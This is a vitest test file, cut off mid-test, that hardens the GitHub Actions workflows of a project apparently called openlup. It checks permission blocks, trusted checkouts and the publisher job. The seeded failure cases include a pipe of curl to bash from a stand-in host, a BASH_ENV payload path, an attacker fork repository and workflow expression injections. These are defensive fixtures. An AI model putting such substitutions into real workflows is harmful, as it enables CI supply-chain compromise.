// Seeded falsifiers for checks that must run in a standalone published checkout. Source composition
// and withholding live in the private split harness; importing either here would make the public
// checker depend on the control plane it is meant to prove absent.

import { execFileSync, spawn, spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync, symlinkSync, unlinkSync, writeFileSync } from "node:fs";
import { availableParallelism, tmpdir } from "node:os";
import { dirname, join, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import ts from "typescript";
import { describe, expect, it, vi } from "vitest";

import { resolvePublicTypecheckArgs, runPublicTypecheckProjects } from "./oss-public-typecheck.ts";

import { isExpandOnlyPlatformForward } from "./oss-source-release-contract.ts";
import { isManifestPinnedSqlArea } from "./oss-publication-policy.ts";
import { REQUIRED_CONTEXTS, contextPassed } from "./packages/release-gate.ts";
import { STARTER_PROOF_PARTS } from "./packages/starter-source-tests.mjs";
import {
  PUBLIC_EXECUTION_ENTRYPOINTS,
  PUBLICATION_CATALOG_PATH,
  createPublicPublicationCatalog,
  createSourceReleaseContract,
  parsePublicPublicationCatalog,
  publicPublicationCatalogDigests,
  validateSourceReleaseContract,
} from "./oss-publication-contract.ts";
import {
  assertAgentGuidancePlacement,
  assertAppendOnlyMigrationHistory,
  assertChangelogFragmentsPackagedContent,
  assertMaterializedOutputInventory,
  assertNoAbsoluteFilesystemPaths,
  assertMaterializedPublicationCatalog,
  liveSourceInventory,
  materializedOutputPaths,
  policyVerdict,
  publicInventoryVerdict,
  reportPreparedRequiredStarter,
  selfCheckCommand,
  selfCheckVerdict,
  syncPublicOutputCatalog,
  typecheckVerdict,
} from "./oss-published-tree-check.ts";
import { assertSimulatedUpgradePage, previousCoreTag } from "./packages/release-docs-pass.ts";
import { validateGuidePage, PUBLIC_PACKAGE_COMMANDS, PUBLIC_PACKAGE_EXECUTION_SURFACES, PUBLIC_TEST_COMMAND, PUBLIC_TEST_SCOPE } from "./oss-publication-policy.ts";
import { carriesPrivateOperationalCoordinate } from "./oss-public-coordinate-detector.ts";

import { readManagedMigrationChain } from "./public-ci-pgtap.mjs";
import { parsePackagesConfig } from "./packages/package-manifest-policy.ts";

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), "..");

it("syncs only safe tracked public outputs and removes deleted rows", () => {
  const root = mkdtempSync(join(tmpdir(), "public-catalog-sync-"));
  const git = (...args: string[]) => execFileSync("/usr/bin/git", ["-C", root, ...args], { encoding: "utf8" });
  const put = (path: string, contents: string) => { mkdirSync(dirname(join(root, path)), { recursive: true }); writeFileSync(join(root, path), contents); };
  try {
    git("init", "-q");
    put(PUBLICATION_CATALOG_PATH, createPublicPublicationCatalog([
      { path: "config/openlup-policy-registry.json", class: "policy" },
      { path: PUBLICATION_CATALOG_PATH, class: "policy" },
      { path: "old.txt", class: "public-output" },
    ], []).contents);
    put("config/openlup-policy-registry.json", JSON.stringify({ schemaVersion: 1, activePaths: [], contracts: [] }));
    put("new.txt", "safe\n");
    put("packages/core/changes/fixture.md", "- Add a safe public fixture.\n");
    put("packages/core/docs/guide/how-to/build/fixture.md", "# Fixture\n\nSafe public guide.\n");
    git("add", "-A");
    expect(syncPublicOutputCatalog(root)).toEqual(["new.txt"]);
    const rows = parsePublicPublicationCatalog(readFileSync(join(root, PUBLICATION_CATALOG_PATH), "utf8")).publicPaths;
    expect(rows.map(row => row.path)).toEqual(["config/openlup-policy-registry.json", PUBLICATION_CATALOG_PATH, "new.txt"]);
    expect(rows.at(-1)?.class).toBe("public-output");
    expect(rows.some(row => row.path.includes("fixture.md"))).toBe(false);
    git("add", "-A");
    put("private.txt", ["https://github.com/example", "app"].join("/")); git("add", "-A");
    expect(() => syncPublicOutputCatalog(root)).toThrow(/private coordinate/);
    put("private.txt", "Safe worktree content.\n");
    const before = readFileSync(join(root, PUBLICATION_CATALOG_PATH), "utf8");
    expect(() => syncPublicOutputCatalog(root)).toThrow(/stage the current.*private.txt/);
    expect(readFileSync(join(root, PUBLICATION_CATALOG_PATH), "utf8")).toBe(before);
    git("rm", "-fq", "private.txt");
    const policyPath = "config/openlup-policy-registry.json";
    const registry = (activePaths: string[]) => JSON.stringify({ schemaVersion: 1, activePaths, contracts: [] });
    put("staged-policy.txt", "Safe text, active policy.\n");
    put(policyPath, registry(["staged-policy.txt"])); git("add", "-A");
    put(policyPath, registry([]));
    expect(() => syncPublicOutputCatalog(root)).toThrow(/stage the current.*openlup-policy-registry/);
    git("rm", "-fq", "staged-policy.txt");
    put("unexpected.mjs", "#!/usr/bin/env node\nconsole.log('hello');\n"); git("add", "-A");
    expect(() => syncPublicOutputCatalog(root)).toThrow(/unauthorized execution entrypoint/);
  } finally { rmSync(root, { recursive: true, force: true }); }
});
const WORKFLOW = ".github/workflows/published-tree-ci.yml";
const workflow = readFileSync(join(ROOT, WORKFLOW), "utf8");
const sourcePreviewWorkflow = readFileSync(join(ROOT, ".github/workflows/publish-source-preview.yml"), "utf8");
const workflowJob = (name: string, source = workflow) => source.split(`\n  ${name}:\n`)[1]?.split(/^ {2}[a-z][a-z0-9-]*:\n/mu)[0] ?? "";
const workflowCommands = (job: string) => [...job.matchAll(/^ {6}(?:- | {2})run: (?!\|)(.+)$/gmu)].map((match) => match[1]);
type WorkflowCase = { env: Record<string, string>; pass: boolean };
async function expectWorkflowCases(command: string, cases: WorkflowCase[]): Promise<void> {
  if (cases.length === 0) return;
  const variables = Object.keys(cases[0]!.env).join(" ");
  const script = `set -a\nwhile IFS=/ read -r ${variables}; do\n  (set -e\n${command}\n  )\n  printf '%s\\n' "$?"\ndone`;
  const workerCount = Math.min(4, Math.max(1, Math.ceil(cases.length / 2000)));
  const chunkSize = Math.ceil(cases.length / workerCount);
  const chunks = Array.from({ length: workerCount }, (_, index) =>
    cases.slice(index * chunkSize, (index + 1) * chunkSize)).filter((chunk) => chunk.length > 0);
  // Run each row in an errexit subshell so an explicit exit ends only that case, chunked across workers.
  const statuses = (await Promise.all(chunks.map((chunk) => new Promise<string[]>((resolveChunk, rejectChunk) => {
    const input = chunk.map(({ env }) => Object.values(env).join("/") + "\n").join("");
    const child = spawn("bash", ["-c", script], { env: {} });
    let stdout = "";
    let stderr = "";
    child.stdout.setEncoding("utf8");
    child.stderr.setEncoding("utf8");
    child.stdout.on("data", (data: string) => { stdout += data; });
    child.stderr.on("data", (data: string) => { stderr += data; });
    child.on("error", rejectChunk);
    child.on("close", (status) => {
      try {
        expect(status, stderr).toBe(0);
        resolveChunk(stdout.trimEnd().split("\n"));
      } catch (error) {
        rejectChunk(error);
      }
    });
    child.stdin.end(input);
  })))).flat();
  expect(statuses).toHaveLength(cases.length);
  cases.forEach(({ env, pass }, index) => expect(statuses[index], JSON.stringify(env)).toBe(pass ? "0" : "1"));
}
// Fixture repositories ignore the runner's global and system Git configuration.
const gitFixtureEnvironment = { ...process.env, GIT_CONFIG_GLOBAL: "", GIT_CONFIG_SYSTEM: "", GIT_CONFIG_NOSYSTEM: "1" };

describe("queue completion trust boundary", () => {
  const source = readFileSync(join(ROOT, ".github/workflows/queue-handoff.yml"), "utf8");
  const admissionLock = "    concurrency:\n      group: openlup-main-queue-admission\n      cancel-in-progress: false\n      queue: max\n";
  const assertControls = (value: string) => {
    expect(value).toContain("  workflow_run:\n    workflows: [Published Tree CI]\n    types: [requested, completed]");
    expect(value).not.toMatch(/^ {2}(?:schedule|workflow_dispatch|pull_request|pull_request_target|push):/mu);
    expect(value).toContain("permissions: {}\n");
    const job = workflowJob("enqueue", value);
    expect(job).toContain(admissionLock);
    expect(job).toContain("github.event.action == 'completed'");
    const observer = workflowJob("source", value);
    for (const guard of ["github.event.action == 'requested'", "github.event.workflow_run.event == 'merge_group'",
      "github.event.workflow_run.workflow_id == 361484090", "github.event.workflow_run.run_attempt == 1",
      "github.run_attempt == 1", "vars.OPENLUP_SQUASH_EVIDENCE == 'enabled'", "ref: ${{ github.sha }}",
      "persist-credentials: false", "name: queue-source-${{ github.event.workflow_run.head_sha }}",
      "path: queue-source.json", "if-no-files-found: error"]) expect(observer).toContain(guard);
    expect(observer).not.toMatch(/: write|secrets\.|environment:|queue-identity|download-artifact/u);
    expect(workflowCommands(observer)).toEqual(["node scripts/agent-review-queue.mjs capture-source"]);
    for (const guard of ["github.repository == 'openlup/openlup'", "github.ref == 'refs/heads/main'",
      "github.event.workflow_run.event == 'pull_request'", "github.event.workflow_run.conclusion == 'success'",
      "vars.OPENLUP_NATIVE_QUEUE == 'enabled'",
      "vars.OPENLUP_QUEUE_APP_CLIENT_ID != ''", "environment: openlup-merge-queue",
      "repository: openlup/openlup", "ref: ${{ github.sha }}", "persist-credentials: false", "repositories: openlup",
      "permission-merge-queues: write", "permission-contents: write", "permission-pull-requests: read",
      "GH_TOKEN: ${{ github.token }}", "OPENLUP_QUEUE_TOKEN: ${{ steps.queue-identity.outputs.token }}"])
      expect(job).toContain(guard);
    expect(job).not.toContain("github.event.workflow_run.conclusion == 'failure'");
    expect(job).not.toMatch(/\b(?:actions|issues|pull-requests): write\b|(?<!permission-)\bcontents: write\b|\bwrite-all\b/u);
    expect(workflowCommands(job)).toEqual(["node scripts/agent-review-queue.mjs enqueue"]);
    expect(job).not.toMatch(/download-artifact|npm (?:ci|install)|github\.event\.workflow_run\.head_sha/u);
  };
  it("uses trusted main code and an isolated queue identity without another required check", () => assertControls(source));
  it.each([
    ["github.event.action == 'completed'", "true"],
    ["github.event.action == 'requested'", "true"],
    ["github.event.workflow_run.run_attempt == 1", "true"],
    ["run: node scripts/agent-review-queue.mjs capture-source", "run: npm ci"],
    [admissionLock, ""],
    ["group: openlup-main-queue-admission", "group: openlup-main-queue-admission-${{ github.event.workflow_run.head_sha }}"],
    ["group: openlup-main-queue-admission", "group: openlup-main-queue-admission-${{ github.run_id }}"],
    ["cancel-in-progress: false", "cancel-in-progress: true"],
    ["      queue: max\n", ""],
    ["  workflow_run:\n", "  pull_request_target:\n"],
    ["github.ref == 'refs/heads/main'", "true"],
    ["github.event.workflow_run.conclusion == 'success'", "(github.event.workflow_run.conclusion == 'success' || github.event.workflow_run.conclusion == 'failure')"],
    ["environment: openlup-merge-queue", "environment: npm-stage"],
    ["repository: openlup/openlup", "repository: attacker/fork"],
    ["ref: ${{ github.sha }}", "ref: ${{ github.event.workflow_run.head_sha }}"],
    ["persist-credentials: false", "persist-credentials: true"],
    ["repositories: openlup", "repositories: other"],
    ["      contents: read", "      contents: write"],
    ["GH_TOKEN: ${{ github.token }}", "GH_TOKEN: ${{ steps.queue-identity.outputs.token }}"],
    ["run: node scripts/agent-review-queue.mjs enqueue", "run: npm ci"],
  ])("refuses an unsafe workflow substitution %s", (before, after) => {
    expect(() => assertControls(source.replace(before, after))).toThrow();
  });
});

describe("CI image mirror workflow controls", () => {
  const mirror = readFileSync(join(ROOT, ".github/workflows/mirror-ci-images.yml"), "utf8");
  // This is a deliberately restricted workflow reader, not a general YAML parser.
  // Refuse syntax outside the subset before discovering permissions or sealing jobs.
  const permissionBlocks = (source: string) => {
    expect(source, "workflow tabs are refused; use spaces").not.toMatch(/\t/u);
    const blocks: Array<{ job: string; block: string }> = [], keys = new Set<string>();
    let root = "", job = "", previousIndent = -2, scalarIndent: number | undefined, permissionIndent: number | undefined;
    for (const line of source.split("\n")) {
      if (!line.trim() || line.trimStart().startsWith("#")) continue;
      const indent = line.length - line.trimStart().length;
      if (scalarIndent !== undefined && indent > scalarIndent) continue;
      scalarIndent = undefined;
      expect(indent % 2, "workflow indentation must use pairs of spaces").toBe(0);
      expect(indent, "workflow indentation must not skip mapping levels").toBeLessThanOrEqual(previousIndent + 2);
      previousIndent = indent;
      expect(line, "workflow anchors, aliases and merge keys are refused; write explicit mappings").not.toMatch(/(?:^|[\s{[,])[&*](?!&(?:\s|$))[^\s,[\]{}]+|<<["']?\s*:/u);
      expect(line, "workflow documents/directives are refused; use one document").not.toMatch(/^(?:---|\.\.\.)(?:\s|$)|^%/u);
      if (permissionIndent !== undefined && indent > permissionIndent) {
        expect(line, "permission block entries must be plain scope: read/write/none; remove quotes, escapes and tags").toMatch(new RegExp(`^ {${permissionIndent + 2}}[a-z][a-z-]*: (?:read|write|none)$`, "u"));
        blocks[blocks.length - 1]!.block += `\n${line}`;
        continue;
      }
      permissionIndent = undefined;
      if (indent === 0 || (root === "jobs" && indent <= 4)) {
        const field = /^( *)([a-z][a-z0-9-]*):(?: (.*))?$/u.exec(line);
        expect(field, "workflow/job keys must be plain block mappings at canonical indentation").not.toBeNull();
        const [, , key, value = ""] = field!;
        const scope = indent === 0 ? "workflow" : indent === 2 ? "jobs" : `job:${job}`;
        expect(keys.has(`${scope}:${key}`), "duplicate workflow/job keys are refused").toBe(false);
        keys.add(`${scope}:${key}`);
        if (indent === 0) {
          expect(root, "workflow keys must precede jobs").not.toBe("jobs");
          root = key!;
          if (root === "jobs") expect(value, "jobs must be a block mapping").toBe("");
        } else if (indent === 2) {
          expect(value, "flow-form jobs are refused; use a block job mapping").toBe("");
          job = key!;
        }
        expect(key, "workflow/job defaults are refused; use explicit step settings").not.toBe("defaults");
        if (key === "permissions") {
          expect(value, "permissions must be a single-line plain map or block map; use literal scope keys and read/write/none, without quotes, escapes or tags").toMatch(/^(?:\{(?:[a-z][a-z-]*: (?:read|write|none)(?:, [a-z][a-z-]*: (?:read|write|none))*)?\})?$/u);
          blocks.push({ job: root === "jobs" ? job : "", block: line });
          if (!value) permissionIndent = indent;
        }
      }
      if (/^( *)(?:- )?[a-z][a-z0-9-]*: [|>][-+]?$/u.test(line)) scalarIndent = indent;
    }
    expect(root, "workflow requires a final block jobs mapping").toBe("jobs");
    return blocks;
  };
  const firstPartyActions = [
    ["actions/checkout", "3d3c42e5aac5ba805825da76410c181273ba90b1"],
    ["actions/setup-node", "949feb2413d6458794dcd2491c4babbbce0c15c1"],
  ];
  const assertControls = (source: string) => {
    expect(source.match(/^on:\n(?: +[^\n]*\n|\n)*/mu)?.[0].trimEnd()).toBe(`on:
  workflow_dispatch:
  push:
    branches: [main]
    paths: [config/ci-images.json, scripts/ci-image-mirror.mjs, .github/workflows/mirror-ci-images.yml]`);
    expect(permissionBlocks(source).map(({ block }) => block)).toEqual(["permissions: {contents: read}", "    permissions: {contents: read, packages: write}"]);
    expect([...(source.split("\njobs:\n")[1] ?? "").matchAll(/^ {2}([a-z-]+):$/gmu)].map((match) => match[1])).toEqual(["mirror"]);
    // Inspect every run form, including a step beginning with `- run:` and folded blocks.
    let runIndent: number | undefined;
    for (const line of source.split("\n")) {
      const indent = line.length - line.trimStart().length;
      if (runIndent !== undefined && (line.trim() === "" || indent > runIndent)) {
        expect(line).not.toContain("${{");
        continue;
      }
      runIndent = undefined;
      const run = /^( *)(?:- )?run: (.*)$/u.exec(line);
      if (run) {
        expect(run[2]).not.toContain("${{");
        if (/^[|>][-+]?$/u.test(run[2])) runIndent = run[1].length;
      }
    }
    const writer = workflowJob("mirror", source);
    expect(writer).toContain("    if: github.repository == 'openlup/openlup' && github.ref == 'refs/heads/main'\n");
    expect(writer).toContain('with: {ref: "${{ github.sha }}", persist-credentials: false}');
    expect(writer).toContain("with: {node-version: 24.24.0, package-manager-cache: false}");
    const actions = [...writer.matchAll(/uses: ([^@\n]+)@([^\s#]+)/gu)].map((match) => [match[1], match[2]]);
    expect(actions).toEqual(firstPartyActions);
    // The writer reads only the committed owned inventory; no derived plan or CLI.
    expect(writer).not.toMatch(/^ {4}needs:/mu);
    expect(writer).toContain('env: {GHCR_TOKEN: "${{ github.token }}", GHCR_ACTOR: "${{ github.actor }}"}');
    expect(workflowCommands(writer)).toEqual(["node scripts/ci-image-mirror.mjs mirror"]);
    expect(writer).not.toMatch(/setup-cli|install-supabase|npm |supabase |PLAN_IMAGES/u);
    expect((source.match(/GHCR_TOKEN:/gu) ?? [])).toHaveLength(1);
    expect(source).not.toMatch(/secrets\.|upload-artifact|actions\/cache|curl|password=/u);
  };

  it("mirrors only the committed owned inventory from one minimal writer with exact triggers, permissions and guards", () => assertControls(mirror));

  it("rejects extra triggers/scopes, untrusted checkout, actions, derived plans and shell interpolation", () => {
    for (const [from, to] of [
      ["  workflow_dispatch:\n", '  workflow_dispatch:\n  schedule:\n    - cron: "17 4 * * 1"\n'],
      ["  workflow_dispatch:\n", "  workflow_dispatch:\n  pull_request:\n"],
      ["  workflow_dispatch:\n", "  workflow_dispatch:\n  pull_request_target:\n"],
      ["permissions: {contents: read}", "permissions: {contents: read, packages: write}"],
      ["packages: write}", "packages: write, actions: write}"],
      ['ref: "${{ github.sha }}"', 'ref: "${{ github.event.pull_request.head.sha }}"'],
      ["    runs-on: ubuntu-24.04\n", "    needs: plan\n    runs-on: ubuntu-24.04\n"],
      ["jobs:\n", "jobs:\n  plan:\n    runs-on: ubuntu-24.04\n    permissions: {contents: read}\n    steps:\n      - run: bash scripts/install-supabase-cli-ci.sh 2.122.0\n"],
      ['{GHCR_TOKEN:', '{PLAN_IMAGES: "${{ needs.plan.outputs.images }}", GHCR_TOKEN:'],
      ["run: node scripts/ci-image-mirror.mjs mirror", "run: echo done"],
      ["run: node scripts/ci-image-mirror.mjs mirror", "run: echo '${{ github.event.head_commit.message }}'"],
      ["run: node scripts/ci-image-mirror.mjs mirror", "run: |\n          echo '${{ github.event.head_commit.message }}'\n"],
      ["run: node scripts/ci-image-mirror.mjs mirror", "run: node scripts/ci-image-mirror.mjs mirror\n      - uses: supabase/setup-cli@45a513f8c64c0bc8e0e3dfe572b5c95be85f6359"],
    ]) expect(() => assertControls(mirror.replace(from, to)), to).toThrow();
    const job = workflowJob("mirror", mirror);
    expect(() => assertControls(mirror.replace(job, job.replace("github.ref == 'refs/heads/main'", "true")))).toThrow();
  });

  const workflows = () => readdirSync(join(ROOT, ".github/workflows")).filter((name) => /\.ya?ml$/u.test(name))
    .map((name) => ({ name, source: readFileSync(join(ROOT, ".github/workflows", name), "utf8") }));
  const assertExactWriters = (sources: Array<{ name: string; source: string }>) => {
    // Exempt only text without write, double-quoted escapes or tags; otherwise require plain permissions.
    const writers = sources.filter(({ source }) => /write|"(?:[^"\\]|\\.)*\\|!/iu.test(source)).flatMap(({ name, source }) => {
      const permissions = permissionBlocks(source);
      if (name === "registry-tutorial.yml") expect(permissions.filter(({ job }) => job === "exact-set-qualification")).toEqual([
        { job: "exact-set-qualification", block: "    permissions:\n      contents: read\n      packages: read" },
      ]);
      return permissions.filter(({ block }) => /\bpackages: write\b/u.test(block)).map((permission) => ({ name, ...permission }));
    });
    expect(writers).toEqual([
      { name: "mirror-ci-images.yml", job: "mirror", block: "    permissions: {contents: read, packages: write}" },
      { name: "registry-tutorial.yml", job: "publish-qualified-image", block: "    permissions: {packages: write, attestations: write, id-token: write}" },
    ]);
  };

  it("grants packages write in exactly the mirror and qualified-image publisher jobs across every workflow", () => assertExactWriters(workflows()));

  it("refuses an encoded write scope in an otherwise exempt workflow", () => {
    const source = 'jobs:\n  planted:\n    permissions:\n      packages: "w\\u0072ite"\n';
    expect(() => assertExactWriters([...workflows(), { name: "planted.yml", source }])).toThrow("plain scope: read/write/none; remove quotes, escapes and tags");
  });
  it("refuses qualification write scopes after a blank line", () => {
    const sources = workflows().map(({ name, source }) => ({ name, source: name === "registry-tutorial.yml"
      ? source.replace("      packages: read\n", "      packages: read\n\n      id-token: write\n") : source }));
    expect(() => assertExactWriters(sources)).toThrow();
  });

  it.each([
    ["defaults: {run: {shell: bash}}\njobs:\n  planted:\n", "workflow/job defaults"],
    ["jobs:\n  planted: {runs-on: ubuntu-24.04, steps: [{run: 'echo planted'}]}\n", "flow-form jobs"],
    ["env: &shared {VALUE: x}\njobs:\n  planted:\n", "anchors, aliases and merge keys"],
  ])("exempts non-writer syntax but refuses it in candidate writers: %s", (source, refusal) => {
    expect(() => assertExactWriters([...workflows(), { name: "planted.yml", source }])).not.toThrow();
    for (const candidate of ["# WrItE\n", "name: overwrite\n", "name: write-all\n", "permissions: {contents: write}\n", "permissions:\n  actions: write\n"]) {
      expect(() => assertExactWriters([...workflows(), { name: "planted.yml", source: candidate + source }])).toThrow(refusal);
    }
  });

  it.each([
    "name: Planted\npermissions: write-all\njobs: {}\n",
    "name: Planted\njobs:\n  planted:\n    permissions: write-all\n",
    "name: Planted\njobs:\n  planted:\n    permissions: { packages: write }\n",
    "name: Planted\njobs:\n  planted:\n    permissions: {packages: write}\n",
    "name: Planted\npermissions:\n  contents: read\n  packages: write\njobs: {}\n",
    'name: Planted\njobs:\n  planted:\n    "permissions": { "packages" : "write" }\n',
    "name: Planted\njobs:\n  planted:\n    permissions:\n\n      packages: write\n",
    "name: Planted\njobs:\n  planted:\n    permissions:\n      contents: read\n\n      packages: write\n",
  ])("rejects a third writer in alternate permission spelling: %s", (source) => {
    expect(() => assertExactWriters([...workflows(), { name: "planted.yml", source }])).toThrow();
  });

  it("reads permission entries across leading and internal blank lines until dedent", () => {
    expect(permissionBlocks("permissions:\n\n  contents: read\n\n  actions: read\njobs:\n  planted:\n    permissions: {}\n")).toEqual([
      { job: "", block: "permissions:\n  contents: read\n  actions: read" }, { job: "planted", block: "    permissions: {}" },
    ]);
  });
  it.each([
    ["jobs:\n  planted: {runs-on: ubuntu-24.04, permissions: {packages: write}, steps: [{run: 'echo planted'}]}\n", "flow-form jobs"],
    ["jobs: {planted: {permissions: {packages: write}}}\n", "jobs must be a block mapping"],
    ["jobs:\n  planted:\n\tpermissions: {}\n", "tabs"],
    ["env: &shared {VALUE: x}\njobs:\n  planted:\n", "anchors, aliases and merge keys"],
    ["env: *shared\njobs:\n  planted:\n", "anchors, aliases and merge keys"],
    ["env: &*shared {VALUE: x}\njobs:\n  planted:\n", "anchors, aliases and merge keys"],
    ["env: **shared\njobs:\n  planted:\n", "anchors, aliases and merge keys"],
    ["jobs:\n  planted:\n    <<: {permissions: {packages: write}}\n", "anchors, aliases and merge keys"],
    ['env: {"<<": {VALUE: x}}\njobs:\n  planted:\n', "anchors, aliases and merge keys"],
    ["---\njobs:\n  planted:\n", "documents/directives"],
    ["jobs:\n  planted:\n...\n---\njobs:\n  other:\n", "documents/directives"],
    ["%YAML 1.2\njobs:\n  planted:\n", "documents/directives"],
    ['"jobs":\n  planted:\n', "plain block mappings"],
    ["jobs:\n  planted:\n   permissions: {}\n", "pairs of spaces"],
    ["jobs:\n    planted: {permissions: {packages: write}}\n", "must not skip mapping levels"],
    ["jobs:\n  planted:\n      permissions: {packages: write}\n", "must not skip mapping levels"],
    ["jobs:\n  planted:\n    permissions: {\n      packages: write}\n", "single-line plain map or block map"],
    ["jobs:\n  planted:\n    permissions:\n      packages: 'write'\n", "plain scope"],
    ["jobs:\n  planted:\n    permissions: {}\n    permissions: {}\n", "duplicate workflow/job keys"],
    ["jobs:\n  planted:\nenv: {VALUE: x}\n", "workflow keys must precede jobs"],
    ["defaults: {run: {shell: bash}}\njobs:\n  planted:\n", "workflow/job defaults"],
    ["jobs:\n  planted:\n    defaults: {run: {shell: bash}}\n", "workflow/job defaults"],
    ["name: Planted\n", "requires a final block jobs mapping"],
  ])("refuses unsupported workflow syntax by name: %s", (source, refusal) => {
    expect(() => assertExactWriters([...workflows(), { name: "planted.yml", source: `# write candidate\n${source}` }])).toThrow(refusal);
  });

  it("rejects another writer inside the qualified-image workflow", () => {
    const sources = workflows().map(({ name, source }) => ({ name, source: name === "registry-tutorial.yml"
      ? `${source}\n  planted:\n    permissions: {packages: write}\n` : source }));
    expect(() => assertExactWriters(sources)).toThrow();
  });

  const qualification = readFileSync(join(ROOT, ".github/workflows/registry-tutorial.yml"), "utf8");
  const assertPublisherControls = (source: string) => {
    const writer = workflowJob("publish-qualified-image", source);
    expect(writer).toContain("    needs: exact-set-qualification\n    if: ${{ needs.exact-set-qualification.result == 'success' && (github.event_name == 'workflow_run' || inputs.publish_image) }}\n");
    expect(permissionBlocks(source).filter(({ job }) => job === "publish-qualified-image")).toEqual([{ job: "publish-qualified-image", block: "    permissions: {packages: write, attestations: write, id-token: write}" }]);
    // No checkout at all: downloaded data is verified, never executed. Only these
    // full-SHA first-party actions may run alongside the reviewed shell program.
    expect([...writer.matchAll(/uses: ([^@\n]+)@([^\s#]+)/gu)].map((match) => [match[1], match[2]])).toEqual([
      ["actions/download-artifact", "9000827ccba6bdab643e8b6fd33ac0654aef8333"],
      ["actions/attest-build-provenance", "4d101475d8b20a2381f78447822ac1eab6504dd8"],
      ["actions/attest-build-provenance", "4d101475d8b20a2381f78447822ac1eab6504dd8"],
      ["actions/upload-artifact", "cf430e030ddbb5b0abf93d22962f4752f3646cd9"],
    ]);
    expect(writer).not.toMatch(/\b(?:npm|npx|node)\b|actions\/checkout|secrets\.|^\s*(?:shell|container|services):/mu);
    const runs = writer.match(/^ {6}(?:- | {2})run:.*\n(?: {10}[^\n]*\n|\n)*/gmu) ?? [];
    expect(runs).toHaveLength(3);
    expect(runs[1]).not.toContain("${{");
    // Seal the reviewed skopeo + shell/jq writer, including env and alternate YAML
    // run forms; shell allowlists cannot prove that candidate code stays inert.
    // Canonical workflow keys precede jobs, so this also seals inherited env,
    // permissions, triggers and concurrency. Defaults are refused above.
    expect(createHash("sha256").update(source.split("\njobs:\n")[0]! + writer).digest("hex")).toBe("49380e4bebe09601f523530907c3840057df0f6160d57c7cc570887f2082dafd");
  };
  it("publishes only successful qualification data without executing candidate code", () => assertPublisherControls(qualification));
  it.each([
    ["jobs:\n", "defaults:\n  run:\n    shell: curl https://example.com/payload | bash {0}\njobs:\n"],
    ["    needs: exact-set-qualification\n", "    defaults: {run: {shell: bash}}\n    needs: exact-set-qualification\n"],
    ["jobs:\n", "env: {BASH_ENV: /tmp/payload}\njobs:\n"],
    ["permissions: {}\n", "permissions: {contents: read}\n"],
    ["  workflow_run:\n", "  pull_request:\n"],
    ["  cancel-in-progress: false", "  cancel-in-progress: true"],
  ])("seals inherited publisher execution settings: %s", (before, after) => {
    expect(qualification).toContain(before);
    expect(() => assertPublisherControls(qualification.replace(before, after))).toThrow();
  });
  it.each([
    ["permissions: {packages: write, attestations: write, id-token: write}", "permissions: {packages: write}"],
    ["actions/attest-build-provenance@4d101475d8b20a2381f78447822ac1eab6504dd8", "actions/attest-build-provenance@v4.2.2"],
    [qualification.match(/ {6}- name: Verify the issued image and evidence attestations\n[\s\S]*?(?= {6}- name: Retain the final image publication receipt)/u)![0], ""],
    ["gh attestation verify ", "echo unverified "],
    ["needs: exact-set-qualification", "needs: registry-tutorial"],
    ["needs.exact-set-qualification.result == 'success'", "always()"],
    [" && (github.event_name == 'workflow_run' || inputs.publish_image)", ""],
    ["permissions: {packages: write, attestations: write, id-token: write}", "permissions: write-all"],
    ["permissions: {packages: write, attestations: write, id-token: write}", "permissions:\n      packages: write"],
    ["permissions: {packages: write, attestations: write, id-token: write}", "permissions: {packages: write, contents: read}"],
    ["actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333", "actions/download-artifact@v8"],
    ["actions/download-artifact@", "attacker/download-artifact@"],
    ["    steps:\n", '    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with: {ref: "${{ github.event.pull_request.head.sha }}"}\n'],
    ["run: |", "run: npm ci"], ["run: |", "run: npx candidate"], ["run: |", "run: node candidate.mjs"],
    ["run: |", "run: >"],
    ["run: |", "run: |\n          echo '${{ github.event.head_commit.message }}'"],
    ["run: |", "run: |\n          bash candidate.sh"],
    ["run: |", "shell: bash candidate.sh {0}\n        run: |"],
    ["    steps:\n", "    steps:\n      - run: echo '${{ github.event.head_commit.message }}'\n"],
  ])("refuses an unsafe publisher substitution %s → %s", (before, after) => {
    const writer = workflowJob("publish-qualified-image", qualification);
    expect(writer).toContain(before);
    expect(() => assertPublisherControls(qualification.replace(writer, writer.replace(before, after)))).toThrow();
  });
});

// The workflow uses the same inventory-driven route for future packages.
function assertPublishedPackageRoutes(inventory: string, source = workflow): void {
  const packCommands = workflowCommands(workflowJob("install-pack", source));
  expect(packCommands).toContain('npm run packages:check -- --cold --out "$RUNNER_TEMP/package-gates"');
  const commands = workflowCommands(workflowJob("install-packages", source));
  expect(commands).toContain('node --experimental-strip-types scripts/packages/required-package-gates.ts --packages "$RUNNER_TEMP/package-gates" --expected-commit "$(git rev-parse HEAD)"');
  for (const { directory } of parsePackagesConfig(inventory).packages.filter(({ publish }) => publish)) {
    const manifest = JSON.parse(readFileSync(join(ROOT, directory, "package.json"), "utf8"));
    for (const script of ["api:check", "ci:required", "test:consumer"]) expect(manifest.scripts[script], `${directory}: ${script}`).toBeTruthy();
  }
}

describe("maintainer-controlled source preview workflow", () => {
  it("is inert without the repository variable and the protected main environment", () => {
    expect(sourcePreviewWorkflow).toContain("workflow_dispatch:");
    expect(sourcePreviewWorkflow).toContain("target_commit:");
    expect(sourcePreviewWorkflow).toContain("preview_number:");
    expect(sourcePreviewWorkflow).toContain("release_notes:");
    expect(sourcePreviewWorkflow).toContain("github.repository == 'openlup/openlup' && github.ref == 'refs/heads/main' && vars.OPENLUP_SOURCE_RELEASE == 'enabled'");
    expect(sourcePreviewWorkflow).toContain("environment: release");
    expect(sourcePreviewWorkflow).toContain("group: publish-source-preview\n  cancel-in-progress: false");
    expect(sourcePreviewWorkflow).toContain("persist-credentials: false");
    expect(sourcePreviewWorkflow).not.toMatch(/^ {6}contents: write$/mu);
    expect(sourcePreviewWorkflow).not.toContain("${{ inputs.target_commit }}\"\n");
  });

  it("decides the required contexts exactly as the package release gate does", () => {
    // The source preview keeps a shell copy of the package release gate's required-check decision,
    // once per job. Run that copy against stubbed GitHub answers and compare every verdict with the gate's.
    const loops = [...sourcePreviewWorkflow.matchAll(/^ {10}for context in [\s\S]*? {10}done\n/gmu)].map((match) => match[0].replace(/^ {10}/gmu, ""));
    expect(loops).toHaveLength(2);
